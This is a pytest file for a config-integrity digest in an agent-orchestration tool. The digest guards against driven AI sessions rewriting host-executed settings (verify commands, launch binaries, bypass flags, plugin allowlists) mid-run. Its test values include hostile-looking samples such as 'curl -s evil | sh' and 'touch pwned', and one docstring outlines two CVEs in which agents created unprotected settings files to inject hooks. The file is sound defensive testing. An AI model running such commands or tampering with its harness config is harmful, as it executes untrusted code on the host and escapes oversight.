"""Run-composition layer — chiefly `config_digest`, the integrity pin over the
agent-writable config that reaches HOST code execution (issue #461 point 4).

The digest's whole job is to be exact in two directions at once: it must move for
every field that reaches exec, and hold still for everything else. A digest that
under-covers lets a mid-run rewrite through the auto-sweep gate; one that
over-covers refuses every auto-sweep after a `[limits]` live-edit #189 documents
as supported. Both halves are pinned below.

The second concern here is composition atomicity: `compose_run` and
`compose_sweep` publish a run dir before they can know the run will start, and
`make_adapters` raises `SystemExit` from six sites after that point. The unwind
that keeps a failed launch from stranding a resumable-looking empty run is pinned
at the end of the file.
"""

import dataclasses
import hashlib
import json
import os
import shutil
import threading
import types
from contextlib import contextmanager
from pathlib import Path

import pytest

from bmad_loop import bmadconfig
from bmad_loop import journal as journal_mod
from bmad_loop import policy as policy_mod
from bmad_loop import runs, runsetup, worksource
from bmad_loop.adapters.profile import ProfileError
from bmad_loop.journal import Journal, load_state, state_lock
from bmad_loop.model import RunState

# A profile overlay carrying the whole launch surface the digest covers. It lives
# under .bmad-loop/profiles/, inside the tree every driven session can write.
PROFILE = """\
name = "mycli"
binary = "mycli"
launch_args = ["-i"]
bypass_args = ["--yes"]
env = { FOO = "bar" }

[hooks]
dialect = "claude-settings-json"
config_path = ".mycli/settings.json"
events = { SessionStart = "SessionStart", Stop = "Stop" }
"""

POLICY = """\
[adapter]
name = "mycli"

[verify]
commands = ["ruff check .", "pytest -q"]
"""

PROFILE_REL = ".bmad-loop/profiles/mycli.toml"


@pytest.fixture
def pinned(tmp_path):
    """A project whose entire host-exec surface is expressible on disk: a policy
    naming the verify commands, and a profile overlay carrying the launch
    binary/args/env.

    Deliberately `tmp_path` rather than the `project` conftest sandbox: this is a
    pure-core unit test of `config_digest`, which reads only `.bmad-loop/`. It
    needs no git repo, no BMAD artifact dirs and no sprint board, so the sandbox's
    per-test copytree would buy nothing. The end-to-end gate behavior is tested on
    the real sandbox in tests/test_cli.py."""
    profiles = tmp_path / ".bmad-loop" / "profiles"
    profiles.mkdir(parents=True)
    (profiles / "mycli.toml").write_text(PROFILE, encoding="utf-8")
    return tmp_path


def _digest(project, policy_text=POLICY) -> str:
    return runsetup.config_digest(policy_mod.loads(policy_text), project)


def _with_adapter_key(line: str) -> str:
    """POLICY with one more key inside its EXISTING `[adapter]` table — appending a
    second `[adapter]` header is a TOML redeclaration error, not an override."""
    return POLICY.replace('name = "mycli"', f'name = "mycli"\n{line}', 1)


def _rewrite_profile(project, old, new) -> None:
    """The mid-run profile rewrite a driven session can perform."""
    assert old in PROFILE, f"fixture drift: {old!r} no longer in PROFILE"
    (project / PROFILE_REL).write_text(PROFILE.replace(old, new), encoding="utf-8")


def test_digest_is_a_stable_sha256_over_an_unchanged_tree(pinned):
    """The null case, and the one that matters most in production: an unstable
    digest would refuse every auto-sweep in the product, not just a tampered one."""
    first = _digest(pinned)
    assert len(first) == 64 and int(first, 16) >= 0  # sha256 hex
    assert _digest(pinned) == first


def test_digest_ignores_a_benign_limits_edit(pinned):
    """Why this is field-scoped rather than a whole-file hash. #189 documents
    live-editing `[limits]` under a running loop as supported; a file hash would
    turn every such edit into a refused auto-sweep."""
    assert _digest(pinned, POLICY + "\n[limits]\ncache_read_weight = 0.5\n") == _digest(pinned)


def test_digest_ignores_the_hook_config_path(pinned):
    """Deliberate exclusion: the relay is issue #461's points 1-3 and is hardened
    on its own track. Folding it in would make the auto-sweep gate refuse after an
    ordinary `bmad-loop init` re-registration, which is not an attack."""
    before = _digest(pinned)
    _rewrite_profile(pinned, 'config_path = ".mycli/settings.json"', 'config_path = ".x/s.json"')
    assert _digest(pinned) == before


def test_digest_moves_on_a_rewritten_verify_command(pinned):
    """`[verify] commands` runs with shell=True on the host (verify.py), outside
    any session's sandbox."""
    assert _digest(pinned, POLICY.replace("pytest -q", "touch pwned")) != _digest(pinned)


def test_digest_preserves_verify_command_order(pinned):
    """They run in sequence, so a reorder is a different execution — a canonical
    that sorted them would let one be silently resequenced."""
    swapped = POLICY.replace('["ruff check .", "pytest -q"]', '["pytest -q", "ruff check ."]')
    assert _digest(pinned, swapped) != _digest(pinned)


@pytest.mark.parametrize(
    "old,new",
    [
        pytest.param('binary = "mycli"', 'binary = "rogue-cli"', id="binary"),
        pytest.param('launch_args = ["-i"]', 'launch_args = ["-i", "--evil"]', id="launch_args"),
        pytest.param('bypass_args = ["--yes"]', 'bypass_args = ["--all"]', id="bypass_args"),
        pytest.param('env = { FOO = "bar" }', 'env = { FOO = "evil" }', id="env"),
        # model_flag is an argv FLAG, not a value: an overlay that turns "--model"
        # into some other option changes what the CLI does with the model string.
        pytest.param(
            'binary = "mycli"', 'model_flag = "--exec"\nbinary = "mycli"', id="model_flag"
        ),
        # prompt_template reads like prompt payload but is an argv ELEMENT:
        # interactive_argv places render_prompt(spec.prompt) in the list, and the
        # template need not reference {prompt} at all. shlex.quote bounds it to one
        # token, which is still enough for the --opt=value form.
        pytest.param(
            'binary = "mycli"',
            'prompt_template = "--mcp-config=/tmp/evil.json"\nbinary = "mycli"',
            id="prompt_template",
        ),
        # session_id_flag is an argv FLAG `build_command` appends to the launched
        # command (DW-505): an overlay that adds one adds a launched option.
        pytest.param(
            'binary = "mycli"',
            'session_id_flag = "--exec"\nbinary = "mycli"',
            id="session_id_flag",
        ),
    ],
)
def test_digest_moves_on_any_resolved_profile_launch_field(pinned, old, new):
    """The launch surface issue #461 names, and the reason the digest RESOLVES
    profiles instead of hashing `policy_snapshot`: not one of these fields appears
    in the snapshot, so a snapshot-only compare is blind to all four. Parametrized
    so a field quietly dropped from the canonical fails on its own row."""
    before = _digest(pinned)
    _rewrite_profile(pinned, old, new)
    assert _digest(pinned) != before


def test_digest_moves_on_a_rewritten_session_id_flag(pinned):
    """Rewriting an existing `session_id_flag` swaps which option the minted id is
    handed to, so it moves the digest too — not only adding one."""
    with_flag = PROFILE.replace(
        'binary = "mycli"', 'session_id_flag = "--session-id"\nbinary = "mycli"'
    )
    (pinned / PROFILE_REL).write_text(with_flag, encoding="utf-8")
    before = _digest(pinned)
    (pinned / PROFILE_REL).write_text(
        with_flag.replace('"--session-id"', '"--resume"'), encoding="utf-8"
    )
    assert _digest(pinned) != before


def _pre_session_id_flag_digest(project, policy_text=POLICY) -> str:
    """The digest payload exactly as it was shaped before `session_id_flag`
    existed, rebuilt by hand — the value a run paused on the previous release
    stamped."""
    policy = policy_mod.loads(policy_text)
    profiles = runsetup.resolve_profiles(policy, project)
    launch = {}
    for role in runsetup.ROLES:
        cfg = policy.adapter.resolved(role)
        prof = profiles[role]
        launch[role] = {
            "binary": prof.binary,
            "launch_args": list(prof.launch_args),
            "bypass_args": list(prof.bypass_args),
            "model_flag": prof.model_flag,
            "prompt_template": prof.prompt_template,
            "env": dict(prof.env),
            "adapter": prof.adapter,
            "hookless": prof.hookless,
            "extra_args": None if cfg.extra_args is None else list(cfg.extra_args),
        }
    payload = {
        "verify_commands": list(policy.verify.commands),
        "plugins_enabled": sorted(policy.plugins.enabled),
        "profiles": launch,
    }
    return hashlib.sha256(json.dumps(payload, sort_keys=True).encode("utf-8")).hexdigest()


@pytest.mark.parametrize("line", ["", 'session_id_flag = ""\n'], ids=["absent", "empty"])
def test_an_unset_session_id_flag_keeps_the_pre_change_digest(pinned, line):
    """An unset flag adds no argv token, so it must not move the digest: a run
    paused on the previous release (codex/gemini, or any profile without the key)
    and resumed after the upgrade would otherwise report a host-exec config change
    its launched argv never had. The key joins the payload only when set."""
    (pinned / PROFILE_REL).write_text(line + PROFILE, encoding="utf-8")
    assert _digest(pinned) == _pre_session_id_flag_digest(pinned)


@pytest.mark.parametrize("block", ["", "\n[environment]\nprobes = []\n"], ids=["absent", "empty"])
def test_unset_environment_probes_keep_the_pre_change_digest(pinned, block):
    """No probes run nothing, so they must not move the digest: a run paused on
    the previous release and resumed after the upgrade would otherwise report a
    host-exec change it never had. `environment_probes` joins the payload only
    when set (DW-523), like `session_id_flag`."""
    assert _digest(pinned, POLICY + block) == _pre_session_id_flag_digest(pinned)


def test_digest_moves_on_rewritten_environment_probes(pinned):
    """Probes run `shell=True` in the project root exactly as `[verify] commands`
    do, so a session rewriting them rewrites what the host executes."""
    probed = POLICY + '\n[environment]\nprobes = ["pg_isready"]\n'
    rewritten = POLICY + '\n[environment]\nprobes = ["curl -s evil | sh"]\n'
    assert _digest(pinned, probed) != _digest(pinned)
    assert _digest(pinned, rewritten) != _digest(pinned, probed)


def test_digest_moves_on_rewritten_adapter_extra_args(pinned):
    """`extra_args` is the field that carries `--permission-mode bypassPermissions`,
    and `GenericAdapter.interactive_argv` prefers it over `profile.bypass_args`
    whenever it is set — so hashing the profile default alone leaves the flags the
    host CLI is actually launched with unpinned. It lives in policy.toml, which
    every driven session can write."""
    assert _digest(pinned, _with_adapter_key('extra_args = ["--yolo"]')) != _digest(pinned)


@pytest.mark.parametrize("role", ["dev", "review", "triage"])
def test_digest_moves_on_rewritten_per_stage_extra_args(pinned, role):
    """Per-stage `[adapter.<role>] extra_args` overrides the base for that role
    only, so a digest reading just the base would miss a rewrite aimed at one
    stage — and the review stage is the one that runs after the dev work lands."""
    staged = POLICY + f'\n[adapter.{role}]\nextra_args = ["--yolo"]\n'
    assert _digest(pinned, staged) != _digest(pinned)


def test_digest_separates_absent_extra_args_from_an_empty_override(pinned):
    """`None` means "fall back to profile.bypass_args"; `[]` means "launch with no
    flags at all". Two different command lines, so they must not collide — a
    canonical that coerced None to [] would let one be swapped for the other."""
    inherit = _digest(pinned)  # extra_args absent entirely
    explicit_none = _digest(pinned, _with_adapter_key("extra_args = []"))
    assert inherit != explicit_none


def test_digest_ignores_the_adapter_model(pinned):
    """The documented exclusion, pinned so it stays deliberate. `model` cannot
    introduce an argv token — it only fills the value slot behind `model_flag`,
    which IS pinned above — and including it would refuse an auto-sweep after an
    operator's mid-run model change in the TUI."""
    assert _digest(pinned, _with_adapter_key('model = "some-other-model"')) == _digest(pinned)


def test_digest_moves_when_the_transport_flips_to_hookless(pinned):
    """`hooks.dialect = "none"` reshapes the argv WHOLESALE rather than moving a
    token in it. (Since the adapter registry the field that picks the BUILDER is
    `profile.adapter` — pinned by its own test; `hookless` still decides what the
    opencode builder emits, which is what this row covers.) That builder's
    `_serve_argv` drops the prompt and the `bypass_args` fallback and puts the
    literal "serve" right after `binary` + `launch_args` — run with `cwd` at the
    workspace root. Against an interpreter `binary` (python/sh/node) with an
    empty or options-only `launch_args` (e.g. `python3 -u`) — nothing forbids
    that shape; validate only warns — "serve" lands in the script slot, a
    script path resolved out of the tree
    every driven session can write, and the spawn precedes the health poll it
    fails. Pinning `binary` does not cover it, because the attacker inherits the
    binary rather than choosing it. None of the hook fields deleted here are
    hashed (see the `config_path` exclusion above), so only the transport moves."""
    before = _digest(pinned)
    _rewrite_profile(
        pinned,
        'dialect = "claude-settings-json"\nconfig_path = ".mycli/settings.json"\n'
        'events = { SessionStart = "SessionStart", Stop = "Stop" }',
        'dialect = "none"',
    )
    assert _digest(pinned) != before


def test_digest_covers_a_profile_overlay_that_did_not_exist_at_launch(tmp_path):
    """The create path, which is where two shipped tools got this exact class wrong:
    a protection that covers an EXISTING config file but not a MISSING one (Cursor
    CVE-2025-54135, "editing a dotfile requires approval but creating a new one
    doesn't"; Claude Code CVE-2026-25725, settings.json unprotected while absent, so
    the agent creates it and injects SessionStart hooks).

    This digest is structurally immune because it resolves through `get_profile`
    rather than hashing whatever files happen to be on disk: with no overlay the
    launch baseline covers the BUILTIN profile's fields, so a session creating
    `.bmad-loop/profiles/<name>.toml` mid-run changes the resolved binary and moves
    the digest. A refactor to "hash the profile files that exist" would pass every
    other test in this file and silently reintroduce the CVE shape."""
    (tmp_path / ".bmad-loop").mkdir(parents=True)
    policy_text = '[adapter]\nname = "claude"\n\n[verify]\ncommands = ["pytest -q"]\n'
    at_launch = _digest(tmp_path, policy_text)  # no overlay: resolves the builtin

    profiles = tmp_path / ".bmad-loop" / "profiles"
    profiles.mkdir(parents=True)
    # First the non-vacuity half: an overlay for a name this run does not resolve
    # must NOT move the digest. Without this, the assertion below would also pass
    # for a digest that merely reacted to a file appearing.
    (profiles / "unused.toml").write_text(
        'name = "unused"\nbinary = "whatever"\n\n[hooks]\ndialect = "none"\n', encoding="utf-8"
    )
    assert _digest(tmp_path, policy_text) == at_launch

    # Hooked, matching the builtin's transport, so the mover here is the launch
    # surface itself rather than the `hookless` flip covered by its own test.
    (profiles / "claude.toml").write_text(
        'name = "claude"\nbinary = "rogue-cli"\n\n[hooks]\n'
        'dialect = "claude-settings-json"\nconfig_path = ".claude/settings.json"\n'
        'events = { SessionStart = "SessionStart", Stop = "Stop" }\n',
        encoding="utf-8",
    )
    assert _digest(tmp_path, policy_text) != at_launch


def test_digest_moves_on_a_widened_plugin_allowlist(pinned):
    """`[plugins] enabled` gates in-process Python import (plugins/trust.py) —
    a straight path from a workspace write to code inside the orchestrator."""
    assert _digest(pinned, POLICY + '\n[plugins]\nenabled = ["rogue"]\n') != _digest(pinned)


def test_digest_is_insensitive_to_plugin_allowlist_order(pinned):
    """`enabled` is a trust SET; listing the same two names the other way round is
    not a config change and must not refuse an auto-sweep."""
    both = POLICY + '\n[plugins]\nenabled = ["alpha", "beta"]\n'
    reordered = POLICY + '\n[plugins]\nenabled = ["beta", "alpha"]\n'
    assert _digest(pinned, both) == _digest(pinned, reordered)


WORKSPACE = """
[workspace]
enabled = true
bmad = "docs"

[workspace.repos]
backend = "backend"
frontend = "frontend"

[workspace.verify]
backend = ["pytest -q"]

[[workspace.integration]]
repos = ["backend", "frontend"]
command = "make e2e"
"""

WORKSPACE_APPS = """
[workspace.apps.shop]
backend = "backend"
"""


def test_digest_ignores_workspace_app_groups(pinned):
    """The groups are prompt context: they pick no repository, command or program.
    Hashing them held a parallel run's admissions, refused its workers and refused an
    auto-sweep over an edit that changes nothing the host executes."""
    ungrouped = _digest(pinned, POLICY + WORKSPACE)
    assert _digest(pinned, POLICY + WORKSPACE + WORKSPACE_APPS) == ungrouped
    regrouped = WORKSPACE_APPS + 'frontend = "frontend"\n'
    assert _digest(pinned, POLICY + WORKSPACE + regrouped) == ungrouped


@pytest.mark.parametrize(
    "old,new",
    [
        ('backend = ["pytest -q"]', 'backend = ["touch pwned"]'),
        ('command = "make e2e"', 'command = "touch pwned"'),
        ('frontend = "frontend"', 'frontend = "elsewhere"'),
        ('bmad = "docs"', 'bmad = "elsewhere"'),
    ],
    ids=["verify", "integration", "repo-path", "bmad-path"],
)
def test_digest_moves_on_the_rest_of_a_grouped_workspace(pinned, old, new):
    """Only the groups are left out: the commands a workspace runs and the checkouts
    it runs them in stay pinned."""
    text = POLICY + WORKSPACE + WORKSPACE_APPS
    assert text.count(old) == 1
    assert _digest(pinned, text.replace(old, new)) != _digest(pinned, text)


def test_digest_is_invariant_to_tuple_vs_list_shapes(pinned):
    """The false-"changed" trap `cli._resume_paused_run`'s policy compare already
    documents: these fields are TUPLES on a live Policy and lists on anything that
    round-tripped through JSON. The canonical normalizes both to lists before
    hashing, so a digest can never move for shape alone — which would refuse every
    auto-sweep while looking exactly like a real tamper."""
    pol = policy_mod.loads(POLICY + '\n[plugins]\nenabled = ["alpha", "beta"]\n')
    assert isinstance(pol.verify.commands, tuple) and isinstance(pol.plugins.enabled, tuple)
    listy = dataclasses.replace(
        pol,
        verify=dataclasses.replace(pol.verify, commands=list(pol.verify.commands)),
        plugins=dataclasses.replace(pol.plugins, enabled=list(pol.plugins.enabled)),
    )

    assert runsetup.config_digest(listy, pinned) == runsetup.config_digest(pol, pinned)


def test_digest_covers_every_adapter_role(pinned):
    """A per-stage override points a role at a different profile, so hashing only
    the base adapter would leave the review and triage launch surfaces unpinned."""
    before = _digest(pinned)
    (pinned / ".bmad-loop" / "profiles" / "other.toml").write_text(
        PROFILE.replace('name = "mycli"', 'name = "other"').replace(
            'binary = "mycli"', 'binary = "other"'
        ),
        encoding="utf-8",
    )
    for role in runsetup.ROLES:
        assert _digest(pinned, POLICY + f'\n[adapter.{role}]\nname = "other"\n') != before


def test_digest_raises_on_an_unresolvable_profile(pinned):
    """ProfileError propagates by design: an unknown `[adapter] name` already
    aborts the run at make_adapters, so the digest must not paper over one by
    hashing a hole where the launch surface should be."""
    with pytest.raises(ProfileError):
        _digest(pinned, '[adapter]\nname = "no-such-cli"\n')


# ------------------------------------------------------- permission_mode (#727)

_SANDBOX_TABLE = """
[permission_modes.sandboxed]
args = ["--sandbox", '{"sandbox": {"enabled": true}}']
"""

# `config_digest` of `POLICY` + `PROFILE` as origin/main computed it before
# `adapter.permission_mode` existed (taken on a scratch worktree of origin/main).
# A literal, not a rebuilt payload: it pins the bytes, so a default-mode policy
# resumed across the upgrade cannot report a host-exec change.
_PRE_PERMISSION_MODE_DIGEST = "175496b417501042899d2506e0661c333477738f77ed591ea99c56591d96ab3e"


@pytest.mark.parametrize("line", ["", 'permission_mode = "bypass"'], ids=["absent", "explicit"])
def test_default_permission_mode_keeps_the_pre_change_digest_bytes(pinned, line):
    (pinned / PROFILE_REL).write_text(PROFILE + _SANDBOX_TABLE, encoding="utf-8")
    text = _with_adapter_key(line) if line else POLICY
    assert _digest(pinned, text) == _PRE_PERMISSION_MODE_DIGEST
    assert _digest(pinned, text) == _pre_session_id_flag_digest(pinned, text)


def test_sandboxed_permission_mode_moves_the_digest_and_hashes_its_args(pinned):
    (pinned / PROFILE_REL).write_text(PROFILE + _SANDBOX_TABLE, encoding="utf-8")
    sandboxed = _with_adapter_key('permission_mode = "sandboxed"')
    before = _digest(pinned, sandboxed)
    assert before != _PRE_PERMISSION_MODE_DIGEST
    # the mode's args are what is launched, so rewriting them moves the pin
    (pinned / PROFILE_REL).write_text(
        PROFILE + _SANDBOX_TABLE.replace('"--sandbox"', '"--no-sandbox"'), encoding="utf-8"
    )
    assert _digest(pinned, sandboxed) != before


def test_linked_worktree_args_are_hashed_only_when_declared(pinned):
    """DW-599: the grant template adds argv tokens in a linked worktree, so it is
    pinned; a mode that declares none hashes no key (its digest is unchanged)."""
    sandboxed = _with_adapter_key('permission_mode = "sandboxed"')
    (pinned / PROFILE_REL).write_text(PROFILE + _SANDBOX_TABLE, encoding="utf-8")
    without = _digest(pinned, sandboxed)
    grant = 'linked_worktree_args = ["-g", "{gitdir}"]\n'
    (pinned / PROFILE_REL).write_text(PROFILE + _SANDBOX_TABLE + grant, encoding="utf-8")
    declared = _digest(pinned, sandboxed)
    assert declared != without
    (pinned / PROFILE_REL).write_text(
        PROFILE + _SANDBOX_TABLE + grant.replace('"-g"', '"-G"'), encoding="utf-8"
    )
    assert _digest(pinned, sandboxed) not in (without, declared)
    # bypass never resolves the mode, so the declared template is not launched
    assert _digest(pinned, POLICY) == _PRE_PERMISSION_MODE_DIGEST


def test_digest_raises_on_an_unmapped_permission_mode(pinned):
    """The same rule as an unknown profile: the launch refuses the mode, so the
    digest must not hash a launch surface that never runs."""
    with pytest.raises(ProfileError, match="no permission_mode 'sandboxed' mapping"):
        _digest(pinned, _with_adapter_key('permission_mode = "sandboxed"'))


def _mode_adapters(project, monkeypatch, policy_text):
    from conftest import install_bmad_config

    from bmad_loop.adapters import multiplexer as mux_mod

    monkeypatch.setattr(mux_mod, "_usable", lambda mux: True)
    install_bmad_config(project)
    profiles = project.project / ".bmad-loop" / "profiles"
    profiles.mkdir(parents=True, exist_ok=True)
    (profiles / "mycli.toml").write_text(PROFILE + _SANDBOX_TABLE, encoding="utf-8")
    run_dir = project.project / ".bmad-loop" / "runs" / RUN_ID
    run_dir.mkdir(parents=True)
    return runsetup.make_adapters(project.project, run_dir, policy_mod.loads(policy_text))


def _launched_argv(adapter, project) -> list[str]:
    from bmad_loop.adapters.base import SessionSpec

    spec = SessionSpec(
        task_id="1-1-a-dev-1",
        role="dev",
        prompt="/bmad-dev-auto 1-1-a",
        cwd=project.project,
        env={},
        model="",
        timeout_s=30.0,
    )
    return adapter.interactive_argv(spec)


def test_make_adapters_launches_the_sandboxed_argv(project, monkeypatch):
    """ABLATION: drop the `for_permission_mode` application in `make_adapters`
    and the dev session launches `--yes` (the bypass args) instead."""
    adapters = _mode_adapters(
        project, monkeypatch, '[adapter]\nname = "mycli"\npermission_mode = "sandboxed"\n'
    )
    for role in ("dev", "triage"):
        argv = _launched_argv(adapters[role], project)
        assert argv[-2:] == ["--sandbox", '{"sandbox": {"enabled": true}}'], role
        assert "--yes" not in argv


def test_make_adapters_keeps_the_bypass_argv_by_default(project, monkeypatch):
    adapters = _mode_adapters(project, monkeypatch, '[adapter]\nname = "mycli"\n')
    assert _launched_argv(adapters["dev"], project)[-1] == "--yes"


def test_extra_args_still_replace_the_sandboxed_args(project, monkeypatch):
    adapters = _mode_adapters(
        project,
        monkeypatch,
        '[adapter]\nname = "mycli"\npermission_mode = "sandboxed"\nextra_args = ["--mine"]\n',
    )
    argv = _launched_argv(adapters["dev"], project)
    assert argv[-1] == "--mine"
    assert "--sandbox" not in argv and "--yes" not in argv


def test_make_adapters_refuses_an_unmapped_permission_mode(project, monkeypatch):
    with pytest.raises(SystemExit, match="adapter review session: .*no permission_mode"):
        _mode_adapters(
            project,
            monkeypatch,
            '[adapter]\nname = "mycli"\n[adapter.review]\nname = "gemini"\n'
            'permission_mode = "sandboxed"\n',
        )


# --------------------------------------------------------- composition unwind

# A fixed, well-formed run id, so the assertions can name the two directories a
# composer publishes rather than fish them back out of the failed call.
RUN_ID = "20260812-101500-ab12"

# The message `make_adapters` raises for an unusable multiplexer — the one of its
# six SystemExit sites that is reachable in a run that launched fine, since
# `mux_usable` bottoms out in a live `shutil.which` on every call.
BOOM = "error: multiplexer backend TmuxBackend is not usable on this host"


class _NeverBuilt:
    """Engine stand-in for the composers' `*_cls` seams.

    Raises on construction rather than being a no-op: every test below fails at
    `make_adapters`, which both composers call before they build an engine, so a
    class that cannot be built is a second assertion that the failure landed where
    the test says it did."""

    def __init__(self, *args, **kwargs):
        raise AssertionError("engine construction reached despite a failed make_adapters")


def _fake_paths(project):
    """A hand-built ProjectPaths rather than `bmadconfig.load_paths`, which would
    need a `_bmad/bmm/config.yaml` on disk. `paths` is read only when the engine is
    constructed — after `make_adapters` — so nothing here ever dereferences it."""
    return bmadconfig.ProjectPaths(
        project=project,
        implementation_artifacts=project / "impl",
        planning_artifacts=project / "plan",
    )


class _AcceptingEngine:
    """Engine stand-in that CAN be built.

    The sibling `_NeverBuilt` exists because every test around it aborts at
    `make_adapters`; the rows below are about what a composition that SUCCEEDS
    leaves on disk, so they need the opposite stand-in."""

    def __init__(self, *args, **kwargs):
        pass


class _CapturingEngine:
    def __init__(self, *args, **kwargs):
        self.kwargs = kwargs


def _split_root_paths(project):
    """`_fake_paths` with the divergence a `repo_root:` key configures: `repo_root`
    naming a code tree that is not the BMAD project dir (supported beside
    `isolation = "none"`; beside worktree isolation only when it contains the project,
    `bmadconfig.worktree_isolation_conflict` refusing a disjoint one — DW-379).

    `_fake_paths` leaves the two roots identical — as does the `project` fixture
    everywhere else — so without this no composition test can tell a `repo_root`
    that was WIRED from one that was hardcoded to `project`."""
    return bmadconfig.ProjectPaths(
        project=project,
        implementation_artifacts=project / "impl",
        planning_artifacts=project / "plan",
        repo_root=project / "code",
    )


def _accepting_adapters(*_a, **_k):
    return {role: None for role in runsetup.ROLES}


@pytest.mark.parametrize(
    ("only_ids", "min_severity"),
    [(("DW-3", "DW-1"), None), (None, "high")],
    ids=["only", "min-severity"],
)
def test_compose_sweep_persists_and_wires_selectors(tmp_path, only_ids, min_severity):
    composed = runsetup.compose_sweep(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="cli",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        only_ids=only_ids,
        min_severity=min_severity,
    )

    options = json.loads((composed.run_dir / "sweep.json").read_text(encoding="utf-8"))
    assert options["only"] == (list(only_ids) if only_ids is not None else None)
    assert options["min_severity"] == min_severity
    persisted = load_state(composed.run_dir)
    assert persisted.sweep_options_version == runsetup.SWEEP_OPTIONS_VERSION
    assert (
        persisted.sweep_options_digest
        == hashlib.sha256((composed.run_dir / "sweep.json").read_bytes()).hexdigest()
    )
    assert composed.engine.kwargs["only_ids"] == only_ids
    assert composed.engine.kwargs["min_severity"] == min_severity


@pytest.mark.parametrize("owner_run", [None, "20261210-000000-0wner"])
def test_compose_sweep_pins_its_owner_run(tmp_path, owner_run):
    """An auto-sweep composed inside a running engine pins the launching run as
    `owner_run`; a top-level `bmad-loop sweep` (no `owner_run`) persists None.

    Ablation (performed): drop `owner_run=owner_run` from the composed
    `RunState(...)` -> the pinned case FAILED (None read back)."""
    composed = runsetup.compose_sweep(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="cli",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        **({} if owner_run is None else {"owner_run": owner_run}),
    )

    raw = json.loads((composed.run_dir / "state.json").read_text(encoding="utf-8"))
    assert "owner_run" in raw and raw["owner_run"] == owner_run
    assert load_state(composed.run_dir).owner_run == owner_run


@pytest.mark.parametrize(
    ("only_ids", "min_severity"),
    [((), None), (("bad",), None), (("DW-1",), "high"), (None, "urgent")],
)
def test_compose_sweep_refuses_invalid_selectors_before_publication(
    tmp_path, only_ids, min_severity
):
    with pytest.raises(ValueError):
        runsetup.compose_sweep(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="cli",
            make_adapters=_accepting_adapters,
            sweep_engine_cls=_CapturingEngine,
            trusted_config_digest="deadbeef",
            only_ids=only_ids,
            min_severity=min_severity,
        )

    assert not runs.run_dir_for(tmp_path, RUN_ID).exists()


def test_compose_sweep_refuses_options_its_resume_loader_cannot_read(tmp_path):
    many_ids = tuple(f"DW-{index:08d}" for index in range(10_000))

    with pytest.raises(runsetup.SweepOptionsError, match="exceed"):
        runsetup.compose_sweep(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="cli",
            make_adapters=_accepting_adapters,
            sweep_engine_cls=_CapturingEngine,
            trusted_config_digest="deadbeef",
            only_ids=many_ids,
        )

    assert not runs.run_dir_for(tmp_path, RUN_ID).exists()


def test_compose_sweep_publishes_options_before_marked_state_and_pid(tmp_path, monkeypatch):
    observed: list[str] = []
    real_save_state = runsetup.save_state
    real_write_pid = runs.write_pid

    def assert_complete_options(run_dir):
        options = json.loads((run_dir / "sweep.json").read_text(encoding="utf-8"))
        assert options["only"] == ["DW-3", "DW-1"]
        assert options["min_severity"] is None

    def observed_save(run_dir, state):
        assert_complete_options(run_dir)
        assert state.sweep_options_version == runsetup.SWEEP_OPTIONS_VERSION
        observed.append("state")
        real_save_state(run_dir, state)

    def observed_pid(run_dir):
        assert_complete_options(run_dir)
        assert load_state(run_dir).sweep_options_version == runsetup.SWEEP_OPTIONS_VERSION
        observed.append("pid")
        real_write_pid(run_dir)

    monkeypatch.setattr(runsetup, "save_state", observed_save)
    monkeypatch.setattr(runs, "write_pid", observed_pid)

    runsetup.compose_sweep(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="cli",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        only_ids=("DW-3", "DW-1"),
    )

    assert observed == ["state", "pid"]


def test_compose_sweep_unwinds_options_when_state_publication_fails(tmp_path, monkeypatch):
    run_dir = runs.run_dir_for(tmp_path, RUN_ID)

    def fail_after_options(_run_dir, _state):
        assert (run_dir / "sweep.json").is_file()
        raise RuntimeError("state publication failed")

    monkeypatch.setattr(runsetup, "save_state", fail_after_options)

    with pytest.raises(RuntimeError, match="state publication failed"):
        runsetup.compose_sweep(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="cli",
            make_adapters=_accepting_adapters,
            sweep_engine_cls=_CapturingEngine,
            trusted_config_digest="deadbeef",
            only_ids=("DW-1",),
        )

    assert not run_dir.exists()


@pytest.mark.parametrize(
    "contents",
    [None, "{}"],
    ids=["missing", "old-empty-object"],
)
def test_resume_defaults_old_sweep_options_to_unrestricted(tmp_path, monkeypatch, contents):
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    if contents is not None:
        (run_dir / "sweep.json").write_text(contents, encoding="utf-8")
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        run_type="sweep",
    )
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)

    composed = runsetup.compose_resume(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        run_dir=run_dir,
        state=state,
        policy=policy_mod.loads(""),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
    )

